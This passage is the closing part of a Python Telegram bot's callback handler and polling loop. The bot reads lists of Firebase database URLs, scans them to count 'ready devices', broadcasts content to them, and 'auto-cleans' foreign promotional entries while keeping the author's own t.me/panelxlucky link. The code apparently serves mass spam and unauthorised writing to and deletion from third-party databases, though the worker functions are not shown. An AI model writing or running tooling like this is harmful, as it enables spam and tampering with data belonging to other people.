            f"<b>Select target databases to scan:</b>"
        )
        edit_telegram_message(cid, mid, del_menu_txt, reply_markup=delete_source_keyboard())
        return

    # ── MATCH & DELETE: From Server links.txt (Direct Start) ──
    if data == "del_from_server":
        if _is_sched_running():
            safe_answer_cb(call.id, "⚠️ Scheduler job is currently running! Wait or check Scheduler → Live Status.", show_alert=True)
            return
        urls = read_server_links()
        if not urls:
            safe_answer_cb(call.id, "❌ links.txt is empty or missing.")
            return

        _set(cid, _new_state(urls=urls, mode="default", action="delete", step="RUNNING", active=True))
        safe_answer_cb(call.id, "🗑️ Starting Auto-Delete...")
        edit_telegram_message(
            cid, mid,
            f"🗑️ <b>STARTING AUTO-CLEAN ACROSS {len(urls):,} DATABASES...</b>\n"
            f"<i>Purging all foreign top/promo spam inline (keeping t.me/panelxlucky)...</i>",
            reply_markup=stop_keyboard()
        )
        threading.Thread(target=_direct_auto_delete_thread, args=(cid, mid, urls), daemon=True).start()
        return

    # ── MATCH & DELETE: From Custom URLs ──
    if data == "del_from_custom":
        _set(cid, _new_state(urls=[], mode="custom", action="delete", step="DEL_CUSTOM_LINKS", prompt_mid=mid))
        bot.answer_callback_query(call.id)
        content = (
            "<b>✏️ CUSTOM LINK INPUT MODE (DELETE)</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🔗 <b>Current URLs Added:</b> <code>0</code>\n\n"
            "Send your Firebase database URLs one by one in chat.\n"
            "When finished, tap <b>Done & Next</b> below:"
        )
        edit_telegram_message(cid, mid, content, reply_markup=custom_links_keyboard())
        return

    # ── Custom Links Done ──
    if data == "custom_done":
        if not job or not job.get("urls"):
            bot.answer_callback_query(call.id, "⚠️ You haven't added any URLs yet!")
            return

        urls = job["urls"]
        if job.get("action") == "delete":
            job["step"] = "RUNNING"
            job["active"] = True
            job["stop"] = False
            safe_answer_cb(call.id, "🗑️ Starting Auto-Delete...")
            edit_telegram_message(
                cid, mid,
                f"🗑️ <b>STARTING AUTO-CLEAN ACROSS {len(urls):,} CUSTOM DATABASES...</b>\n"
                f"<i>Purging all foreign top/promo spam inline (keeping t.me/panelxlucky)...</i>",
                reply_markup=stop_keyboard()
            )
            threading.Thread(target=_direct_auto_delete_thread, args=(cid, mid, urls), daemon=True).start()
            return
        else:
            job["step"] = "SCANNING"
            bot.answer_callback_query(call.id, "Scanning custom links...")
            edit_telegram_message(
                cid, mid,
                f"🔍 <b>Initiating Pre-Scan across {len(urls)} Custom URLs...</b>\n"
                f"<i>Connecting to databases to tally ready devices...</i>"
            )
            threading.Thread(target=_scan_thread, args=(cid, mid, urls), daemon=True).start()
            return

    # ── Launch Broadcast ──
    if data == "start_job":
        if _active_count() >= MAX_CONCURRENT_JOBS:
            bot.answer_callback_query(call.id, f"⚠️ Server maxed ({MAX_CONCURRENT_JOBS} jobs active). Wait 1 min.")
            return

        if not job or not job.get("targets"):
            bot.answer_callback_query(call.id, "Session expired. Tap /start.")
            return

        bot.answer_callback_query(call.id, "Launching Broadcast...")
        job["active"] = True
        job["stop"] = False
        job["step"] = "RUNNING"
        edit_telegram_message(cid, mid, "⚡ <b>Engaging high-speed async broadcast pipelines...</b>")
        threading.Thread(target=_broadcast_thread, args=(cid, job), daemon=True).start()
        return

    # ── Launch Delete ──
    if data == "start_delete_job":
        if _active_count() >= MAX_CONCURRENT_JOBS:
            bot.answer_callback_query(call.id, f"⚠️ Server maxed ({MAX_CONCURRENT_JOBS} jobs active). Wait 1 min.")
            return

        if not job or not job.get("targets"):
            bot.answer_callback_query(call.id, "Session expired. Tap /start.")
            return

        bot.answer_callback_query(call.id, "Starting Deletion...")
        job["active"] = True
        job["stop"] = False
        job["step"] = "RUNNING"
        edit_telegram_message(cid, mid, "🗑️ <b>Engaging high-speed deletion pipelines...</b>")
        threading.Thread(target=_delete_thread, args=(cid, job), daemon=True).start()
        return

    bot.answer_callback_query(call.id)

# ── Polling Guardian ────────────────────────────────────────────────────────
if __name__ == "__main__":
    print("🤖 Broadcast & Cleaner Bot Online...")
    threading.Thread(target=_scheduler_daemon, daemon=True).start()
    # Small initial backoff to allow old Railway deploy container to finish terminating
    time.sleep(2)
    while True:
        try:
            bot.infinity_polling(timeout=30, long_polling_timeout=20)
        except Exception as e:
            err_str = str(e).lower()
            if "409" in err_str or "conflict" in err_str:
                print(f"[409 Conflict] Another instance is active. Retrying in 12s...")
                time.sleep(12)
            else:
                print(f"[Guardian Restart] {e} — restarting polling in 4s...")
                time.sleep(4)
